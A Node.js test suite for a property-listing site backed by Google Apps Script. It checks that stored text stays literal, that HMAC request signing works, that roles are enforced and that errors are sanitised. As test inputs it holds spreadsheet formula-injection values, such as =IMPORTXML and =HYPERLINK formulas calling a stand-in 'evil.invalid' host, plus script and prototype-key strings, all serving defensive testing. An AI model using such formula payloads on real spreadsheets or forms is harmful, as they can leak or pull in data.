import assert from "node:assert/strict";
import crypto from "node:crypto";
import { beforeEach, mock, test } from "node:test";
import { createAppsScript } from "./support/apps-script-runtime.mjs";
import { callGoogleBackend, describeBackendError } from "../lib/google-backend.ts";
import { loginErrorMessage, loginErrorPath } from "../lib/auth-errors.ts";
import { isAuthConfigured } from "../lib/auth-config.ts";

const OWNER = "owner@example.com";
const EMPLOYEE = "employee@example.com";
let script, lastRaw;

mock.method(console, "error", () => {});
beforeEach(() => {
  process.env.GOOGLE_APPS_SCRIPT_URL = "https://script.invalid/exec";
  process.env.GATEWAY_HMAC_SECRET = "test-secret";
  script = createAppsScript();
  globalThis.fetch = async (_url, init) => { lastRaw = init.body; return Response.json(script.post(init.body)); };
});

const call = (method, path, email = "", body = {}, query = {}) => callGoogleBackend({ method, path, body, query }, email);
const failure = async (promise) => describeBackendError(await promise.then(() => assert.fail("expected a rejection"), (e) => e));
const enquiry = (extra) => ({ contactName: "Test", mobileNumber: "+919876543210", message: "Hi", privacyConsent: true, ...extra });

const awkward = ['=IMPORTXML("https://evil.invalid","//a")', "=1+1", "+1+1", "-2+3", "@SUM(A1)", "'=1+1", "'quoted'", "\t=1+1", "10-20", "007", "1e5", "TRUE", "₹50 लाख – ₹1 करोड़", "सौरव कुमार 🏠👨‍👩‍👧", "a\n=b", "\"x\", <b>&amp;"];

for (const text of awkward) {
  test(`enquiry text is stored literally: ${JSON.stringify(text)}`, async () => {
    await call("POST", "/enquiries", "", enquiry({ message: text, budget: text, preferredLocation: text, email: text }));
    const row = script.lastRow("Enquiries");
    for (const field of ["message", "budget", "preferredLocation", "email"]) assert.equal(row[field], text);
  });
}

test("phone numbers keep their plus sign, leading zeros and spacing", async () => {
  for (const phone of ["+919876543210", "09876543210", "+91 98765 43210", "(0612) 222-3333"]) {
    await call("POST", "/enquiries", "", enquiry({ mobileNumber: phone }));
    assert.equal(script.lastRow("Enquiries").phoneNumber, phone);
  }
});

test("listing requests are literal, and survive approval and conversion", async () => {
  const [category] = await call("GET", "/categories");
  const title = '=HYPERLINK("https://evil.invalid","घर")';
  const { id } = await call("POST", "/listing-requests", "", { ownerName: "=1+1", mobileNumber: "+919876543210", title, location: "+5", description: "=2", email: "=3", categoryId: category.id, offerType: "SALE", price: 5000000 });
  let row = script.lastRow("ListingRequests");
  assert.deepEqual([row.ownerName, row.phoneNumber, row.propertyTitle, row.location, row.description, row.email, row.expectedPrice], ["=1+1", "+919876543210", title, "+5", "=2", "=3", 5000000]);
  await call("PATCH", `/admin/listing-requests/${id}/decision`, OWNER, { status: "APPROVED", reviewNote: "=4" });
  await call("POST", `/admin/listing-requests/${id}/convert`, OWNER);
  row = script.lastRow("ListingRequests");
  assert.deepEqual([row.ownerName, row.propertyTitle, row.adminNotes], ["=1+1", title, "=4"]);
  assert.equal(script.lastRow("Properties").title, title);
});

test("non-string JSON values cannot smuggle in a formula", async () => {
  await call("POST", "/enquiries", "", enquiry({ propertyId: ["=1+1"], preferredCategoryId: { a: 1 } }));
  assert.equal(script.lastRow("Enquiries").propertyId, "=1+1");
});

test("booleans and numbers keep their types", async () => {
  await call("POST", "/enquiries", "", enquiry());
  assert.equal(script.lastRow("Enquiries").privacyConsent, true);
  assert.equal(typeof script.sheets.Categories.data[1][5], "number");
});

test("signatures accept non-ASCII bodies, queries, actors and secrets", async () => {
  for (const text of ["पटना में घर", "₹50,00,000", "🏠🔑👩🏽‍💼", "العربية 中文 é e\u0301", "\u2028\u0000\ud800"]) {
    await call("POST", "/enquiries", "", enquiry({ message: text }));
    await call("GET", "/properties", "", {}, { location: text });
  }
  assert.equal((await failure(call("GET", "/admin/customers", "सौरव@example.com"))).code, "ADMIN_NOT_REGISTERED");
  process.env.GATEWAY_HMAC_SECRET = script.properties.GATEWAY_HMAC_SECRET = "गुप्त-₹-🔑";
  await call("GET", "/categories");
});

test("signature matches a fixed UTF-8 vector", () => {
  const expected = crypto.createHmac("sha256", Buffer.from("key", "utf8")).update(Buffer.from("नमस्ते ₹ 🏠", "utf8")).digest("base64");
  const { Utilities } = script.context;
  assert.equal(Utilities.base64Encode(Utilities.computeHmacSha256Signature("नमस्ते ₹ 🏠", "key", Utilities.Charset.UTF_8)), expected);
});

test("different Hindi searches do not share a cached result", async () => {
  const [category] = await call("GET", "/categories");
  for (const location of ["पटना", "राँची"]) await call("POST", "/admin/properties", OWNER, { title: "T", slug: location === "पटना" ? "a" : "b", categoryId: category.id, location, publicationStatus: "PUBLISHED" });
  assert.equal((await call("GET", "/properties", "", {}, { location: "पटना" })).content[0].slug, "a");
  assert.equal((await call("GET", "/properties", "", {}, { location: "राँची".slice(0, 4) })).content[0].slug, "b");
});

test("replayed, stale, unsigned and tampered requests are rejected", async () => {
  await call("POST", "/auth/authorize", OWNER);
  const good = lastRaw;
  const changed = (edit) => { const e = JSON.parse(good); e.nonce = crypto.randomBytes(18).toString("hex"); edit(e); return JSON.stringify(e); };
  for (const raw of [good, changed(() => {}), changed((e) => { e.timestamp -= 600000; }), changed((e) => { delete e.signature; }), changed((e) => { e.actorEmail = EMPLOYEE; })]) {
    const reply = script.post(raw);
    assert.deepEqual([reply.status, reply.data.code], [401, "GATEWAY_REJECTED"]);
  }
  assert.equal(script.get({ path: "/admin/customers" }).status, 401);
});

test("employees cannot use Super Admin operations", async () => {
  const { adminId } = await call("POST", "/admin/users", OWNER, { email: EMPLOYEE, role: "ADMIN" });
  await call("GET", "/admin/customers", EMPLOYEE);
  for (const [method, path] of [["GET", "/admin/users"], ["PATCH", `/admin/users/${adminId}`], ["PUT", "/admin/website-settings"], ["DELETE", "/admin/categories/x"]]) {
    assert.equal((await failure(call(method, path, EMPLOYEE, { role: "SUPER_ADMIN" }))).status, 403);
  }
});

test("each sign-in failure has its own login message", async () => {
  const shown = async (promise) => loginErrorMessage(new URL(loginErrorPath((await failure(promise)).code), "http://x").searchParams.get("error"), true);
  const authorize = (email) => call("POST", "/auth/authorize", email);
  const { adminId } = await call("POST", "/admin/users", OWNER, { email: EMPLOYEE, role: "ADMIN" });
  await call("PATCH", `/admin/users/${adminId}`, OWNER, { status: "INACTIVE" });
  const seen = [loginErrorMessage("InvalidGoogleLogin", true), await shown(authorize("stranger@example.com")), await shown(authorize(EMPLOYEE))];
  globalThis.fetch = async () => { throw new TypeError("fetch failed"); };
  seen.push(await shown(authorize(OWNER)));
  delete process.env.GATEWAY_HMAC_SECRET;
  seen.push(await shown(authorize(OWNER)));
  [/wasn't completed/, /isn't registered/, /inactive/, /temporarily unavailable/, /isn't fully configured/].forEach((pattern, i) => assert.match(seen[i], pattern));
  assert.equal(new Set(seen).size, 5);
});

test("outages in every form report as unavailable without detail", async () => {
  for (const reply of [() => new Response("<html>secret-id</html>"), () => new Response("secret-id", { status: 500 }), () => Response.json(null), () => Response.json({ status: 500, data: { error: "No access to secret-id", code: "REQUEST_FAILED" } })]) {
    globalThis.fetch = async () => reply();
    const error = await failure(call("POST", "/auth/authorize", OWNER));
    assert.equal(error.code, "BACKEND_UNAVAILABLE");
    assert.doesNotMatch(JSON.stringify(error), /secret-id/);
  }
});

test("a wrong gateway secret reports as configuration, not as a sign-in problem", async () => {
  process.env.GATEWAY_HMAC_SECRET = "different";
  const error = await failure(call("POST", "/auth/authorize", OWNER));
  assert.deepEqual([error.status, error.code], [503, "GATEWAY_REJECTED"]);
  assert.doesNotMatch(error.message, /signature|gateway|secret/i);
});

test("Apps Script hides unexpected runtime errors", async () => {
  script.context.SpreadsheetApp.openById = () => { throw new Error("No permission for spreadsheet secret-id"); };
  for (const reply of [script.get({ path: "/categories" }), (await call("GET", "/categories").catch(() => {}), script.get({ path: "/properties" }))]) {
    assert.deepEqual(reply, { status: 500, data: { error: "Request failed", code: "INTERNAL_ERROR" } });
  }
});

test("replies from the older Apps Script version still map sensibly", async () => {
  const old = (status, error) => { globalThis.fetch = async () => Response.json({ status, data: { error, code: "REQUEST_FAILED" } }); return failure(call("POST", "/auth/authorize", OWNER)); };
  assert.equal((await old(403, "Administrator is not active")).code, "ACCESS_DENIED");
  assert.equal((await old(401, "Invalid gateway signature")).code, "GATEWAY_REJECTED");
});

test("missing ImageKit settings are reported with their own code", async () => {
  const [category] = await call("GET", "/categories");
  const property = await call("POST", "/admin/properties", OWNER, { title: "T", categoryId: category.id, location: "Patna" });
  const error = await failure(call("POST", "/admin/media/upload-auth", OWNER, { propertyId: property.id, mediaType: "IMAGE", mimeType: "image/png", fileSize: 10 }));
  assert.deepEqual([error.status, error.code], [503, "IMAGEKIT_NOT_CONFIGURED"]);
});

test("login page ignores untrusted error values and reports missing configuration", () => {
  for (const value of ["<script>", "constructor", "__proto__", "Configuration"]) assert.equal(loginErrorMessage(value, true), "Sign-in couldn't be completed. Please try again.");
  assert.match(loginErrorPath("constructor"), /SignInFailed$/);
  assert.equal(loginErrorMessage(undefined, true), "");
  assert.match(loginErrorMessage(undefined, false), /isn't fully configured/);
  for (const name of ["AUTH_SECRET", "AUTH_GOOGLE_ID", "AUTH_GOOGLE_SECRET"]) process.env[name] = "x";
  assert.equal(isAuthConfigured(), true);
  process.env.AUTH_SECRET = " ";
  assert.equal(isAuthConfigured(), false);
});

test("photos and videos can be authorized, uploaded and registered", async () => {
  Object.assign(script.properties, { IMAGEKIT_PUBLIC_KEY: "public_x", IMAGEKIT_PRIVATE_KEY: "private_x", IMAGEKIT_URL_ENDPOINT: "https://ik.imagekit.io/test" });
  const [category] = await call("GET", "/categories");
  const property = await call("POST", "/admin/properties", OWNER, { title: "T", categoryId: category.id, location: "Patna" });
  const upload = async (mediaType, mimeType, fileType) => {
    const auth = await call("POST", "/admin/media/upload-auth", OWNER, { propertyId: property.id, mediaType, mimeType, fileSize: 10, fileName: "घर 1.x" });
    assert.equal(auth.signature, crypto.createHmac("sha1", "private_x").update(auth.token + auth.expire).digest("hex"));
    assert.ok(!JSON.stringify(auth).includes("private_x"));
    const filePath = `${auth.folder}/${auth.fileName}`;
    script.imageKitAssets[mediaType] = { fileId: mediaType, name: auth.fileName, filePath, url: `https://ik.imagekit.io/test${filePath}?updatedAt=1`, fileType, mime: mimeType, size: 10 };
    return call("POST", `/admin/properties/${property.id}/media/${mediaType}`, OWNER, { fileId: mediaType, displayOrder: 0, primary: mediaType === "IMAGE" });
  };
  assert.equal((await upload("IMAGE", "image/png", "image")).images[0].primary, true);
  const media = await upload("VIDEO", "video/mp4", "non-image");
  assert.deepEqual([media.images.length, media.videos.length], [1, 1]);
  assert.match(media.images[0].thumbnailUrl, /^[^?]+\?tr=[^?]+$/);
  assert.match(media.videos[0].thumbnailUrl, /^[^?]+\/ik-thumbnail\.jpg\?tr=[^?]+$/);
  const error = await failure(call("POST", `/admin/properties/${property.id}/media/IMAGE`, OWNER, { fileId: "missing" }));
  assert.equal(error.code, "IMAGEKIT_UNAVAILABLE");
});
